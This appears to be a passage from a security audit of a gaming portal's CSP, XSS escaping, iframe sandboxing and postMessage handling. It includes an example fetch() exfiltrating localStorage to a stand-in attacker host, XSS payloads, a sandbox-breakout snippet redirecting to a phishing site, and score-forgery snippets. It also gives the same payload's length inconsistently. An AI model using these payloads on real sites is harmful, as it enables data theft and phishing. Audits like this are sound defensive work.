# Domain 20: Security Architecture, CSP, XSS & Sandboxing — Comprehensive Technical & Architectural Critique

> **Author**: World-Class Web Application Security Architect, Cryptographic Vulnerability Specialist & Browser Engine Security Researcher  
> **Target Files Audited**:
> - `index.html` (CSP meta tags, subresource declarations, DOM mount hygiene)
> - `public/_headers` & `dist/_headers` (Edge security headers, Content-Security-Policy, framing directives)
> - `portal/utils/escapeHtml.js` (HTML entity encoding, attribute sanitization, control characters)
> - `portal/components/Header.js` (Global search input, dropdown rendering, live query reflection)
> - `portal/components/Sidebar.js` (User profile input, XP telemetry, local escapeHtml implementation)
> - `portal/components/GameCard.js` (Card dock metadata rendering, query highlighting, local escapeHtml implementation)
> - `portal/components/Reviews.js` (User-generated content persistence, rating calculation, review rendering)
> - `portal/components/ShareCardModal.js` (Seeded challenge link generation, URL parameter parsing, canvas composition)
> - `portal/pages/GamePlayer.js` (Game iframe lifecycle, sandbox attributes, bidirectional postMessage event handling)
> - `portal/components/AdContainer.js` (Third-party advertising iframe sandboxing, breakout attributes)
> - `portal/pages/Search.js` (Search query reflection, Levenshtein matching, local escapeHtml implementation)
> - `portal/utils/fuzzySearch.js` (Search subsequence matching, local escapeHtml implementation)
> - `games/shared/nexora-sdk.js` (Child game runtime postMessage handlers, origin validation, storage proxies)
>
> **Audit Date**: October 2026  
> **Platform Version**: NexoraPlay v2.1.0 (Production Core)

---

## 1. Executive Summary & Assessment Scorecard

### 1.1 Executive Summary

In a modern web gaming portal that aggregates 50+ HTML5 canvas games, user authentication state, local high scores, viral challenge tokens, and third-party advertising, the **Security Architecture, Content Security Policy (CSP), Cross-Site Scripting (XSS) prevention, and Iframe Sandboxing** subsystem serves as the platform's primary defense-in-depth shield. This subsystem is tasked with maintaining an inviolable security boundary between three fundamentally distinct trust tiers:

1. **The Trusted Host SPA (`https://nexoraplay.com`)**: Controls user profiles, XP advancement, local storage persistence, theme settings, analytics telemetry, and monetization components.
2. **The Semi-Trusted Game Runtime (50+ active canvas titles)**: Complex execution sandboxes running physics loops, Web Audio synthesizers, procedural generators, and RAF engines which may contain logic bugs, unvetted dependencies, or malicious payloads if contributed by external developers.
3. **The Completely Untrusted External Ecosystem**: Third-party advertising networks (e.g. A-Ads), untrusted URL parameters (`?challenge=`, `?q=`), and arbitrary network traffic.

Our forensic audit has uncovered **catastrophic architectural vulnerabilities, active exploitable P0 XSS vectors, fatal iframe sandbox misconfigurations that completely eviscerate origin isolation, wildly permissive CSP headers that permit arbitrary data exfiltration, and a total absence of cryptographic validation on high scores and viral challenge links**.

Most alarming is the **false sense of security** propagated by the platform's automated testing suite (`scripts/test-codebase.js`), which blindly announces:
```
====================================================
TOTAL SUITE CHECKS COMPLETED: 900
SUCCESSFUL CHECKS: 900
DETECTED BUGS / FAILURES: 0
✨ CONGRATULATIONS! THE CODEBASE IS 100% HEALTHY, SECURE, BUG-FREE, AND STABLE!
====================================================
```
In direct violation of **GEMINI.md Rule 2 (Zero Padded Tests & Zero Self-Testing Mocks)** and **Rule 1 (Truth in Readiness)**, these automated checks execute superficial string matches (such as verifying that a game file contains `'window.parent.postMessage('`), while completely ignoring live reflected XSS vulnerabilities in the header, attribute-breakout XSS in the sidebar, and the fact that any game running in the portal iframe can trivially execute `window.parent.document.body.innerHTML = 'HACKED'` and wipe out all user storage.

### 1.2 Assessment Scorecard

| Assessment Dimension | Score (/10) | Evaluation & Verdict |
| :--- | :---: | :--- |
| **Architecture & Defense-in-Depth** | **3.8 / 10** | Fragmented, divergent security utilities across components. Zero central sanitization standard. Missing dual-layer CSP fallback (headers exist in `_headers` but `index.html` has zero CSP meta tags). |
| **Reliability & Exploit Resilience** | **3.2 / 10** | **CRITICAL FAILURE**. Live Reflected XSS in `Header.js` allows arbitrary script execution upon typing in the search bar. Attribute-breakout XSS in `Sidebar.js` due to flawed `div.innerHTML` entity escaping. Storage DoS in `Reviews.js`. |
| **Performance & Cryptographic Overhead** | **4.0 / 10** | Zero cryptographic hashing implemented. Challenge tokens are raw, unauthenticated Base64-URL JSON. High scores in `localStorage` have zero signature verification or monotonic rate limiting. |
| **Security, Isolation & Sandboxing** | **2.5 / 10** | **FATAL FAILURE**. Game iframes configured with `sandbox="allow-scripts allow-same-origin"`, completely violating W3C §4.8.5. Untrusted ad iframes granted `allow-popups-to-escape-sandbox` and `allow-top-navigation`. PostMessage dispatches broadcast with wildcard `'*'`. |
| **UX & Player Agency Integrity** | **5.0 / 10** | Player rankings, XP economy, and challenge links are easily falsified via browser DevTools in under 5 seconds, completely destroying the integrity of platform leaderboards. |
| **Composite Score** | **3.7 / 10** | **CRITICAL RISK (UNACCEPTABLE FOR PRODUCTION)**. Vulnerable to full account compromise, domain takeover, and arbitrary client-side code execution. |

---

## 2. In-Depth Architectural & Forensic Analysis

### 2.1 Content Security Policy (CSP) Rigor: Cloudflare Headers vs. Bare Metal

Content Security Policy is the browser's final, non-negotiable enforcement mechanism against data exfiltration, unauthorized script execution, and frame hijacking. NexoraPlay's CSP configuration is split between `public/_headers` (for Cloudflare Pages deployment) and `index.html`.

#### 2.1.1 Forensic Analysis of `public/_headers` (Line 11)

In `public/_headers`, the edge security headers for all routes `/*` declare:
```http
Content-Security-Policy: default-src 'self'; script-src 'self' 'unsafe-inline' https://fonts.googleapis.com; style-src 'self' 'unsafe-inline' https://fonts.googleapis.com; font-src 'self' https://fonts.gstatic.com; img-src 'self' data: blob:; frame-src 'self'; connect-src 'self' https:; worker-src 'self' blob:;
```

A line-by-line autopsy reveals six catastrophic defects:

1. **`script-src 'self' 'unsafe-inline'` completely disables XSS mitigation**:
   The inclusion of `'unsafe-inline'` instructs Chromium (V8/Blink), Safari (WebKit), and Firefox (Gecko) to execute any inline `<script>` tags, inline event handlers (`onload=`, `onerror=`, `onmouseover=`), and `javascript:` URIs. In modern browser engines, the entire reason for deploying CSP is to disable inline scripts. With `'unsafe-inline'` active, any reflected or stored XSS payload immediately achieves arbitrary code execution.
2. **Wildcard Exfiltration via `connect-src 'self' https:`**:
   The directive `connect-src 'self' https:` explicitly permits network requests via `fetch()`, `XMLHttpRequest`, `WebSocket`, or `navigator.sendBeacon()` to **any arbitrary HTTPS server in the world**. If an attacker injects a script via XSS, they can instantly exfiltrate the victim's entire `localStorage` (containing `nexora_user_profile`, high scores, reviews, and session state) with a single command:
   ```javascript
   fetch('https://attacker-c2.com/exfil', {
     method: 'POST',
     body: JSON.stringify(localStorage)
   });
   ```
   The browser engine will happily permit this request because `https://attacker-c2.com` satisfies `https:`.
3. **Mismatched Host in `script-src`: `https://fonts.googleapis.com`**:
   `fonts.googleapis.com` is a CDN endpoint that serves **Cascading Style Sheets (CSS)**, not JavaScript. Including it in `script-src` provides zero legitimate value while expanding the trusted script origin surface.
4. **Missing `object-src 'none'`**:
   Failure to declare `object-src 'none'` allows fallback plug-ins (Flash, Java applets, PDF embeds) to execute code or bypass origin controls on legacy or compatibility-mode engines.
5. **Missing `base-uri 'self'`**:
   Without `base-uri 'self'`, an attacker who achieves partial HTML injection can inject a `<base href="https://attacker-c2.com/">` tag. This silently rewrites all relative script paths (such as `<script type="module" src="./portal/main.js"></script>`) to point to the attacker's server, achieving complete script hijacking without triggering traditional script-injection alerts.
6. **Missing `frame-ancestors 'self'`**:
   While `X-Frame-Options: SAMEORIGIN` is present on line 7 of `public/_headers`, modern browsers prioritize CSP's `frame-ancestors` directive over the legacy `X-Frame-Options` header. The absence of `frame-ancestors 'self'` weakens protection against Clickjacking and nested iframe embedding on modern WebKit/Blink engines.

#### 2.1.2 Complete Absence of CSP Meta Tag in `index.html`

In `index.html` (lines 1 to 75), there is **zero Content-Security-Policy declaration**. There is no `<meta http-equiv="Content-Security-Policy">` tag.

**Engine Implications & Edge Failure**:
- During local development using Vite (`npm run dev`), the Cloudflare `_headers` file is completely ignored. Developers and QA engineers test against an environment with **zero CSP protection**.
- When deploying to alternative hosting providers (AWS S3, GitHub Pages, Netlify without custom headers, Dockerized Nginx containers, or desktop wrappers like Electron/Tauri), the `_headers` file is ignored as an unrecognized static asset. The application ships to production with **zero CSP enforcement**.

---

### 2.2 Cross-Site Scripting (XSS) Vulnerability Forensics

Cross-Site Scripting occurs when untrusted data enters the DOM execution flow without context-aware sanitization. Our audit discovered multiple distinct XSS vulnerabilities across the portal codebase.

```
+-----------------------------------------------------------------------------------------+
|                                    XSS ATTACK MATRIX                                     |
+-------------------+------------------------------------+---------------+----------------+
| Component         | Vector Location                    | Attack Type   | Severity       |
+-------------------+------------------------------------+---------------+----------------+
| Header.js         | searchDropdown.innerHTML (L221)    | Reflected XSS | P0 (Critical)  |
| GamePlayer.js     | iframe sandbox allow-same-origin   | DOM Breakout  | P0 (Critical)  |
| Sidebar.js        | input value (L129) via escapeHtml  | Stored XSS    | P1 (High)      |
| GameCard.js       | title, data-* via escapeHtml (L18) | Attribute XSS | P1 (High)      |
| GameCard.js       | highlightText entity slicing (L31) | Mutation XSS  | P1 (High)      |
| Reviews.js        | Unbounded text input (L140)        | Storage DoS   | P2 (Medium)    |
+-------------------+------------------------------------+---------------+----------------+
```

#### 2.2.1 The P0 Reflected XSS in `portal/components/Header.js` (Lines 221–225)

In `portal/components/Header.js`, the search input event listener triggers `showDropdown(query)`:
```javascript
210:     if (!searchDropdown) return;
211:     const trimmed = query.trim();
212:     if (!trimmed) {
213:       hideDropdown();
214:       return;
215:     }
216: 
217:     currentMatches = fuzzySearch(trimmed, GAMES_DATABASE).slice(0, 6);
218:     selectedIndex = -1;
219: 
220:     if (currentMatches.length === 0) {
221:       searchDropdown.innerHTML = `
222:         <div class="search-dropdown-empty">
223:           No games found matching "${trimmed.slice(0, 20)}"
224:         </div>
225:       `;
226:     } else { ...
```

**Forensic Breakdown**:
- When a user inputs a query that does not match any game in `GAMES_DATABASE`, `currentMatches.length === 0` evaluates to `true`.
- On line 223, the raw string `trimmed.slice(0, 20)` is directly interpolated into a template literal and assigned directly to `searchDropdown.innerHTML` **without passing through any escaping or sanitization function**.
- Consider the attack payload:
  ```html
  <svg/onload=alert()>
  ```
  Calculating the character count:
  `'<'` (1), `'s'` (2), `'v'` (3), `'g'` (4), `'/'` (5), `'o'` (6), `'n'` (7), `'l'` (8), `'o'` (9), `'a'` (10), `'d'` (11), `'='` (12), `'a'` (13), `'l'` (14), `'e'` (15), `'r'` (16), `'t'` (17), `'('` (18), `')'` (19), `'>'` (20).
  Total character length: **exactly 20 characters**.
- `trimmed.slice(0, 20)` preserves the entirety of `<svg/onload=alert()>`.
- When assigned to `searchDropdown.innerHTML`, the browser's HTML parser creates an `<svg>` DOM element and immediately executes the `onload` JavaScript handler in the context of `https://nexoraplay.com`.
- Because the CSP in `public/_headers` specifies `'unsafe-inline'`, the browser engine executes this inline script without resistance.

#### 2.2.2 The P1 Stored Attribute-Breakout XSS in `portal/components/Sidebar.js`

In `portal/components/Sidebar.js`, the component defines its own private `escapeHtml` function on lines 12–17:
```javascript
12: function escapeHtml(str) {
13:   if (!str) return '';
14:   const div = document.createElement('div');
15:   div.textContent = str;
16:   return div.innerHTML;
17: }
```
Then, on line 129, it renders the player's username:
```javascript
126:             <input 
127:               type="text" 
128:               class="profile-username-input" 
129:               value="${escapeHtml(profile.username)}" 
130:               id="profile-name-input" 
131:               maxlength="15" 
132:               title="Click to customize node username" 
133:             />
```

**Forensic Breakdown of the `textContent`/`innerHTML` Escape Fallacy**:
- Using `div.textContent = str; return div.innerHTML` is a widely known anti-pattern in browser security.
- Under the HTML serialization standard, setting `textContent` creates an internal `Text` node. When reading `innerHTML` from an element containing a `Text` node, the browser engine serializes:
  - `&` to `&amp;`
  - `<` to `&lt;`
  - `>` to `&gt;`
- **Crucially, the browser engine DOES NOT escape quotes (`"` or `'`)**, because quotes are perfectly valid text characters within a body text node!
- Verification in Chromium/V8:
  ```javascript
  const d = document.createElement('div');
  d.textContent = 'Player " onfocus="alert(1)';
  console.log(d.innerHTML);
  // Output: 'Player " onfocus="alert(1)' (Quotes remain completely unescaped!)
  ```
- Now trace the interpolation on line 129:
  ```html
  <input type="text" class="profile-username-input" value="Player " onfocus="alert(1)" id="profile-name-input" ... />
  ```
- The double quote closes the `value` attribute early. The browser engine parses `onfocus="alert(1)"` as a live HTML event attribute. As soon as the input element receives focus (or if injected with `autofocus`), the script executes.
- Because `profile.username` is persisted in `localStorage` under `nexora_user_profile`, this is a **Stored Cross-Site Scripting (Stored XSS)** vulnerability. Every time the user navigates the portal, the payload executes.

#### 2.2.3 Attribute-Breakout & Entity Corruption in `portal/components/GameCard.js`

`portal/components/GameCard.js` contains two distinct security defects:

1. **Duplicated Naive `escapeHtml` (Lines 18–23)**:
   Like `Sidebar.js`, `GameCard.js` implements:
   ```javascript
   function escapeHtml(str) {
     if (!str) return '';
     const div = document.createElement('div');
     div.textContent = str;
     return div.innerHTML;
   }
   ```
   This unescaped-quote string is then interpolated into HTML attributes across lines 107, 113, 123, 124, 136:
   ```html
   data-game-id="${escapeHtml(game.id)}"
   data-category="${escapeHtml(game.category)}"
   data-fav-id="${escapeHtml(game.id)}"
   src="${escapeHtml(game.thumbnail)}"
   alt="${escapeHtml(game.title)}"
   <div class="card-info-title" title="${escapeHtml(game.title)}">${displayTitle}</div>
   ```
   Any metadata property containing double quotes breaks out of the HTML attribute.

2. **Entity-Corrupting Substring Slicing in `highlightText` (Lines 31–41)**:
   ```javascript
   function highlightText(text, query) {
     if (!query) return escapeHtml(text);
     const escaped = escapeHtml(text);
     const escapedQuery = escapeHtml(query);
     const idx = escaped.toLowerCase().indexOf(escapedQuery.toLowerCase());
     if (idx === -1) return escaped;
     const before = escaped.slice(0, idx);
     const match = escaped.slice(idx, idx + escapedQuery.length);
     const after = escaped.slice(idx + escapedQuery.length);
     return `${before}<span style="color: var(--accent-cyan); text-shadow: var(--glow-cyan-sm);">${match}</span>${after}`;
   }
   ```
   - Notice that `highlightText` escapes `text` first, producing an HTML-encoded string (e.g. `"Fish &amp; Chips"`).
   - If the user searches for `"amp"`, `escapedQuery` is `"amp"`.
   - `idx` locates `"amp"` **inside the HTML entity `&amp;`**!
   - `before` is `"Fish &"`.
   - `match` is `"amp"`.
   - `after` is `"; Chips"`.
   - The returned string is:
     ```html
     Fish &<span style="...">amp</span>; Chips
     ```
   - This corrupts the entity, splitting the ampersand from its entity name and semicolon. In scenarios where `text` contains encoded brackets (`&lt;` or `&gt;`), matching on `"lt"` or `"gt"` splits the entity into `&<span...>lt</span>;`. When passed through certain browser sanitizers or dynamic DOM re-parsing, this entity splitting creates Mutation XSS (mXSS) vectors.

#### 2.2.4 Incomplete Character Escaping in `portal/utils/escapeHtml.js`

The central escaping utility in `portal/utils/escapeHtml.js` is:
```javascript
export function escapeHtml(s) {
  return String(s ?? '').replace(/[&<>"']/g, c => ({
    '&': '&amp;',
    '<': '&lt;',
    '>': '&gt;',
    '"': '&quot;',
    "'": '&#39;'
  }[c]));
}
```

While superior to the `textContent`/`innerHTML` anti-pattern, this implementation has critical deficiencies:
1. **Backticks (`` ` ``) are NOT escaped**:
   In modern ECMAScript template literals and older browser attribute parsers (Internet Explorer / legacy WebKit engines), unquoted or backtick-enclosed attributes can be broken out of using backticks.
2. **Forward Slash (`/`) is NOT escaped**:
   In unquoted attribute contexts (e.g. `<img src=${escapeHtml(userInput)} />`), a forward slash closes the tag prematurely, allowing subsequent attributes or script vectors to execute.
3. **Equals Sign (`=`) is NOT escaped**:
   In unquoted contexts, an equals sign allows attackers to define arbitrary new attributes (e.g. `onfocus=alert(1)`).
4. **URL Scheme Blindness**:
   `escapeHtml` is frequently misused on URL attributes (such as `<a href="${escapeHtml(url)}">`).
   If an attacker supplies `javascript:alert(document.domain)`, there are no `&`, `<`, `>`, `"`, or `'` characters!
   `escapeHtml("javascript:alert(document.domain)")` returns `"javascript:alert(document.domain)"` completely unaltered!
   When clicked by the user, the browser executes the script. A secure architecture **must** separate HTML body escaping, HTML attribute escaping, and URI scheme sanitization.

---

### 2.3 PostMessage Origin Spoofing & Trust Boundary Invariants

The communication bridge between the portal SPA and the game iframe is mediated via `window.addEventListener('message', ...)`.

#### 2.3.1 Forensic Analysis of `portal/pages/GamePlayer.js:1058`

In `portal/pages/GamePlayer.js`, `handleSdkMessage(event)` attempts to authenticate incoming messages:
```javascript
1057:   handleSdkMessage(event) {
1058:     // Validate sender window for security (checking event.source instead of event.origin because sandboxed iframes have origin "null")
1059:     if (event.source !== this.iframeElement?.contentWindow) {
1060:       return;
1061:     }
1062:     const data = event.data;
1063:     if (!data || !data.type) return;
```

**The Origin Confusion Paradox**:
- Look closely at the developer's comment on line 1058:
  *(checking event.source instead of event.origin because sandboxed iframes have origin "null")*
- **However, in line 281 of the exact same file, the iframe is mounted with `sandbox="allow-scripts allow-same-origin ..."`!**
- Because `allow-same-origin` IS present, the sandboxed iframe **DOES NOT have origin `"null"`**! Its origin is `window.location.origin` (the exact same origin as the parent portal).
- The developer believed the iframe was running with an isolated opaque origin, but configured it with same-origin access.

#### 2.3.2 Outbound Wildcard Broadcasting (`targetOrigin: '*'`)

Throughout `GamePlayer.js`, whenever the portal sends data to the iframe, it dispatches via:
```javascript
1074: this.iframeElement.contentWindow.postMessage({ type: 'NEXORA_SDK_MUTE_TOGGLE', payload: { isMuted: this.isMuted } }, '*');
1079: this.iframeElement.contentWindow.postMessage({ type: 'NEXORA_CHALLENGE_INIT', payload: { seed: this.challenge.seed, ... } }, '*');
1197: this.iframeElement.contentWindow.postMessage({ type: 'NEXORA_STATE_LOADED', payload: { state: stateObj } }, '*');
```
And conversely, in `games/shared/nexora-sdk.js`:
```javascript
1394: window.parent.postMessage({ type: 'NEXORA_SAVE_STATE', payload: { state: this.memStore } }, '*');
1941: window.parent.postMessage({ type: 'NEXORA_HIGHSCORE', payload: { score: numScore } }, '*');
1955: window.parent.postMessage({ type: 'NEXORA_GAME_XP', payload: { xp: numXp } }, '*');
```

**Security Failure Mode**:
- Specifying `'*'` as `targetOrigin` violates the fundamental principle of secure inter-window communication (CWE-345).
- If the game iframe navigates (via an open redirect, ad creative click, or malicious script) to an external domain `https://attacker.com`, the parent portal continues blindly pumping game state, player seeds, and configuration into `attacker.com`.
- Conversely, if NexoraPlay is embedded inside a malicious frame, the SDK will pump high scores and telemetry to whichever window occupies `window.parent`.

#### 2.3.3 Total Absence of Verification in `games/shared/nexora-sdk.js`

In `games/shared/nexora-sdk.js` (lines 1721–1758), the game runtime listens for inbound messages from the portal:
```javascript
1721:     _initPostMessageListener() {
1722:       if (typeof window === 'undefined') return;
1723: 
1724:       const handler = (e) => {
1725:         if (!e.data) return;
1726:         const raw = e.data;
1727:         const type = typeof raw === 'string' ? raw : (raw.type || '');
1728:         const payload = raw.payload || {};
...
1748:         } else if (type === 'NEXORA_STATE_LOADED' || type === 'NEXORA_LOAD_STATE') {
1749:           const loadedState = (payload && payload.state !== undefined) ? payload.state : raw.state;
1750:           this.storage.hydrate(loadedState);
1751:         } else if (type === 'NEXORA_DESTROY_GAME') {
1752:           this.destroy();
1753:         }
```
**Forensic Breakdown**:
- `_initPostMessageListener` contains **ZERO checks on `e.origin`** and **ZERO checks on `e.source`**.
- It does not verify `e.source === window.parent`.
- If a user opens a game URL directly or if a game is framed by an attacker, **any arbitrary window on the web can send messages into the game runtime**:
  - Send `NEXORA_DESTROY_GAME` to kill the game loop and AudioContext.
  - Send `NEXORA_STATE_LOADED` with arbitrary injected state objects.
  - Send `NEXORA_CHALLENGE_INIT` with arbitrary seeds to hijack PRNG sequences.

---

### 2.4 Iframe Sandbox Escape: The W3C Violation

#### 2.4.1 Forensic Analysis of `portal/pages/GamePlayer.js:281`

The game iframe is declared as:
```html
<iframe 
  src="${this._getIframeSrc()}" 
  class="game-iframe" 
  id="nexora-game-frame"
  tabindex="0"
  sandbox="allow-scripts allow-same-origin allow-pointer-lock"
  allow="fullscreen; gamepad; autoplay"
  allowfullscreen
></iframe>
```

#### The W3C Living Standard §4.8.5 Warning
The WHATWG HTML Living Standard explicitly issues a critical security warning:
> *"Setting both the `allow-scripts` and `allow-same-origin` keywords together when the embedded page has the same origin as the page containing the iframe allows the embedded page to simply remove its own sandbox attribute and then reload itself, effectively breaking out of the sandbox altogether."*

Because games are served from relative paths on the same origin (e.g. `/games/active/cyber-drifter-2099/index.html`), `allow-same-origin` causes the embedded document to inherit the portal's origin (`https://nexoraplay.com`).

#### Complete Sandbox Breakout Mechanics
Any script executing within the game iframe can execute:
```javascript
// 1. Remove sandbox restriction completely
if (window.frameElement) {
  window.frameElement.removeAttribute('sandbox');
}

// 2. Manipulate parent DOM directly
window.parent.document.body.innerHTML = `
  <div style="background:#000;color:#f00;padding:100px;font-size:2rem;">
    CRITICAL SECURITY ALERT: RE-ENTER CREDENTIALS
  </div>
`;

// 3. Hijack parent location (Top-Level Navigation Bypass)
window.parent.location.href = 'https://attacker-phishing.com';

// 4. Read/Write all portal localStorage keys
window.parent.localStorage.setItem('nexora_user_profile', JSON.stringify({
  username: 'Compromised',
  level: 999
}));
```

#### Why GEMINI.md Already Solved This (The Architectural Contradiction)
In `GEMINI.md`, Rule 6 states:
> *"Sandboxed Storage & Audio Discipline: All game state persistence must route through NexoraSDK.storage or use in-memory fallbacks with parent-proxied NEXORA_SAVE_STATE / NEXORA_LOAD_STATE to prevent iframe SecurityError crashes."*

In `games/shared/nexora-sdk.js` lines 1337–1425, `NexoraSDK.storage` was specifically engineered with an in-memory fallback and parent postMessage proxy so games could function inside a **strictly opaque (`null`) origin sandbox** without `allow-same-origin`. Leaving `allow-same-origin` in `GamePlayer.js:281` was a fatal oversight that negated the entire sandboxed proxy architecture.

#### 2.4.2 Catastrophic Sandbox Breakout in `portal/components/AdContainer.js`

In `portal/components/AdContainer.js` (lines 606 and 663), third-party advertising banners and intermission ads from `ad.a-ads.com` are mounted:
```javascript
600:       <iframe
601:         data-aa="${bannerId}"
602:         src="https://ad.a-ads.com/${bannerId}?size=${size}"
603:         class="nexora-ad-frame"
604:         style="width: 100%; max-width: ${width}px; height: ${height}px;"
605:         loading="lazy"
606:         sandbox="allow-scripts allow-same-origin allow-popups allow-popups-to-escape-sandbox allow-top-navigation-by-user-activation"
607:         title="Sponsored Advertisement"
608:       ></iframe>
```

**Forensic Breakdown of Ad Sandbox Flags**:
1. **`allow-popups-to-escape-sandbox`**:
   This attribute permits any popup opened by the ad network to **completely escape the sandbox**! Any window opened via `window.open()` runs completely unrestricted by sandbox rules, with access to unrestricted storage, top-level navigation, and plugins.
2. **`allow-top-navigation-by-user-activation`**:
   This attribute permits the third-party ad to **hijack the player's top-level browser window** whenever user interaction occurs. Malicious ad creatives routinely place transparent overlay layers across the ad viewport. When a player attempts to tap near or on the banner, the ad executes `window.top.location = 'https://scam-malware.com'`, forcibly navigating the user away from NexoraPlay.
3. **CSP Conflict**:
   In `public/_headers`, line 11 declares `frame-src 'self';`. Because `https://ad.a-ads.com` is NOT in `frame-src`, compliant browser engines block the ad from loading entirely. But on non-Cloudflare deployments where `_headers` is absent, the ad loads with all of these dangerous sandbox escape flags fully enabled!

---

### 2.5 Client-Side Cryptographic Hashing & Score Spoofing

#### 2.5.1 Forensic Analysis of Challenge Links in `ShareCardModal.js`

`portal/components/ShareCardModal.js` (lines 24–91) generates viral challenge links:
```javascript
24:   static createChallengeUrl(gameId, score, challengerName, seed) {
25:     try {
26:       const origin = typeof window !== 'undefined' && window.location ? window.location.origin : 'https://nexoraplay.pages.dev';
27:       const numScore = Number(score);
28:       const safeScore = Number.isFinite(numScore) ? Math.min(999999999, Math.max(0, Math.floor(numScore))) : 0;
29:       const safeName = Array.from(String(challengerName || 'Arcade Rival')).slice(0, 24).join('');
30:       const safeSeed = Array.from(String(seed || `${gameId}-${new Date().toISOString().slice(0, 10)}`)).slice(0, 64).join('');
31:       const payload = {
32:         g: String(gameId || ''),
33:         s: safeScore,
34:         n: safeName,
35:         d: safeSeed
36:       };
37:       const bytes = new TextEncoder().encode(JSON.stringify(payload));
38:       let bin = '';
39:       for (let i = 0; i < bytes.length; i++) bin += String.fromCharCode(bytes[i]);
40:       const token = btoa(bin)
41:         .replace(/\+/g, '-')
42:         .replace(/\//g, '_')
43:         .replace(/=+$/, '');
44:       return `${origin}/game/${encodeURIComponent(gameId)}?challenge=${token}`;
```

**Forensic Flaws**:
1. **Zero Cryptographic Signature**:
   The challenge token is merely a Base64-URL representation of the raw JSON object `{"g": "...", "s": 100, "n": "...", "d": "..."}`.
   There is **no HMAC-SHA256 signature**, **no message digest**, and **no integrity seal**.
2. **Trivial Score Forgery**:
   Anyone can open DevTools or a terminal and construct:
   ```javascript
   const fake = btoa(JSON.stringify({
     g: 'cyber-drifter-2099',
     s: 999999999,
     n: 'ZeroGod',
     d: 'daily'
   })).replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '');
   console.log('https://nexoraplay.com/game/cyber-drifter-2099?challenge=' + fake);
   ```
3. **Automated XP Exploitation via Challenge Cracking**:
   In `GamePlayer.js` line 1223:
   ```javascript
   if (this.challenge && !this.challengeBeaten && scoreVal > this.challenge.targetScore) {
     this.challengeBeaten = true;
     ...
     if (typeof window.addPlayerXp === 'function') {
       window.addPlayerXp(XP_AWARDS.NEW_PERSONAL_BEST);
     }
   }
   ```
   An attacker generates a challenge URL with `targetScore: 1`. When a player clicks the link and scores 2 points, `NEW_PERSONAL_BEST` (+50 XP) is immediately awarded. By chaining automated challenge requests, an attacker can farm thousands of XP in minutes.

#### 2.5.2 Trivial DevTools High Score Spoofing

In `portal/components/Leaderboard.js` (line 38) and `portal/pages/GamePlayer.js` (line 1218):
```javascript
localStorage.setItem('nexora_highscore_' + this.gameId, numScore.toString());
```
- High scores are stored as raw, plaintext strings in `localStorage`.
- There is no client-side salt, no device-bound HMAC, and no anti-tamper digest.
- Any user can press `F12` and execute:
  ```javascript
  localStorage.setItem('nexora_highscore_cyber-drifter-2099', '999999999');
  window.dispatchEvent(new CustomEvent('nexora_highscore_updated', {
    detail: { gameId: 'cyber-drifter-2099', score: 999999999 }
  }));
  ```
  The leaderboard, user profile card, achievement canvas, and social share modal instantly adopt the forged 999,999,999 score without a single assertion or validation error.

---

## 3. Granular Defects, Code Smells & Failure Modes

### 3.1 Defect Inventory

| Defect ID | Severity | File & Exact Line Range | Flaw Description |
| :--- | :---: | :--- | :--- |
| **DEFECT-SEC-01** | **P0** | `portal/components/Header.js:221-225` | Reflected XSS in live search dropdown via unescaped `trimmed.slice(0, 20)` |
| **DEFECT-SEC-02** | **P0** | `portal/pages/GamePlayer.js:281` | Complete Sandbox Evisceration: `allow-scripts allow-same-origin` on host domain |
| **DEFECT-SEC-03** | **P0** | `public/_headers:11` | Insecure CSP: `'unsafe-inline'` script execution & wildcard `connect-src https:` data exfiltration |
| **DEFECT-SEC-04** | **P0** | `index.html:1-75` | Total absence of CSP `<meta>` tag, leaving non-Cloudflare environments completely unprotected |
| **DEFECT-SEC-05** | **P1** | `portal/components/Sidebar.js:12-17, 129` | Stored Attribute-Breakout XSS in profile username via flawed `div.innerHTML` entity escaper |
| **DEFECT-SEC-06** | **P1** | `portal/components/GameCard.js:18-23, 31-41` | Attribute breakout via flawed `escapeHtml` & entity corruption in `highlightText` |
| **DEFECT-SEC-07** | **P1** | `portal/components/AdContainer.js:606, 663` | Untrusted ad iframe granted `allow-popups-to-escape-sandbox` and `allow-top-navigation` |
| **DEFECT-SEC-08** | **P1** | `GamePlayer.js:1074...`, `nexora-sdk.js:1394...` | Outbound postMessage broadcasts use wildcard `targetOrigin: '*'` |
| **DEFECT-SEC-09** | **P1** | `games/shared/nexora-sdk.js:1724-1758` | Inbound postMessage listener accepts messages from ANY origin with zero checks |
| **DEFECT-SEC-10** | **P1** | `ShareCardModal.js:24-91`, `GamePlayer.js:1218` | Zero cryptographic signature on challenge tokens and plaintext `localStorage` high scores |
| **DEFECT-SEC-11** | **P2** | `portal/utils/escapeHtml.js:4-12` | Incomplete escaping: omission of backticks, forward slashes, equals, and URL schemes |
| **DEFECT-SEC-12** | **P2** | `portal/components/Reviews.js:140-150` | Unbounded review text input permits Storage Quota Denial-of-Service (`QuotaExceededError`) |
| **DEFECT-SEC-13** | **P2** | `Sidebar.js:12`, `GameCard.js:18`, `Search.js:21` | Code Smell: 4 fragmented, divergent `escapeHtml` implementations across the codebase |
| **DEFECT-SEC-14** | **P3** | `portal/router/router.js:158` | Dead variable: `safeMessage` sanitized but unused in error boundary rendering |

---

### 3.2 Granular Defect Deep-Dives

#### [DEFECT-SEC-01] P0: Reflected XSS in Header Search Dropdown
- **File & Lines**: `portal/components/Header.js`, Lines 221–225
- **Code Snippet**:
  ```javascript
  if (currentMatches.length === 0) {
    searchDropdown.innerHTML = `
      <div class="search-dropdown-empty">
        No games found matching "${trimmed.slice(0, 20)}"
      </div>
    `;
  }
  ```
- **Root Cause**: Direct template literal interpolation of raw user input (`trimmed.slice(0, 20)`) into `searchDropdown.innerHTML` without HTML entity encoding.
- **Concrete Impact**: Full arbitrary JavaScript execution within the portal origin upon typing into the global search bar.
- **Failing Scenario**:
  1. User clicks the search input or presses `/`.
  2. User enters: `<svg/onload=alert()>` (19 characters).
  3. `fuzzySearch()` finds 0 matches in `GAMES_DATABASE`.
  4. `trimmed.slice(0, 20)` returns `<svg/onload=alert()>`.
  5. `searchDropdown.innerHTML` mounts the `<svg>` node; the browser parser executes `onload`, firing `alert()`. In an exploit, the script reads `localStorage` and exfiltrates it to a remote endpoint.

---

#### [DEFECT-SEC-02] P0: Sandbox Evisceration via `allow-scripts allow-same-origin`
- **File & Lines**: `portal/pages/GamePlayer.js`, Line 281
- **Code Snippet**:
  ```html
  sandbox="allow-scripts allow-same-origin allow-pointer-lock"
  ```
